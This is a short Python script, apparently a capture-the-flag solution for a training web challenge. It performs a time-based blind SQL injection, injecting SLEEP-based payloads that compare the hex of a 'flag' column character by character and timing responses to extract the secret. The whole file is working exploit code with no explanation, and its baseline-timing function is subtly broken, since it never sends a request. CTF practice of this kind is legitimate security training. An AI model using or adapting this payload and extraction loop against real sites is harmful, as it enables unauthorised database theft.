import injLib
from time import time

def hexToASCII(hexx):
    ascii = ""

    for i in range(0, len(hexx), 2):
        part = hexx[i : i + 2]
        ch = chr(int(part, 16))
        ascii += ch
    
    return ascii

def tempoDiRispostaMedio():
    
    media = 0

    for _ in range(3):
        t = time()
        question = f"1' and (select 1 from secret where HEX(asecret) LIKE 'f%')='1"
        t = time() - t
        media += t

    return media/3


inj = injLib.Inj('http://web-17.challs.olicyber.it')

dictionary = '0123456789abcdef'
result = ''

tempoMedio = tempoDiRispostaMedio()
tempoDiAttesa = tempoMedio + 1

while True:
    for c in dictionary:
        question = f"1' and (select SLEEP({tempoDiAttesa}) from flags where HEX(flag) LIKE '{result+c}%')='1"
        start = time()
        response, error = inj.time(question)
        elapsed = time() - start
        if elapsed  > tempoDiAttesa:
            result += c
            break
    else:
        break

print(bytes.fromhex(result).decode('utf-8'))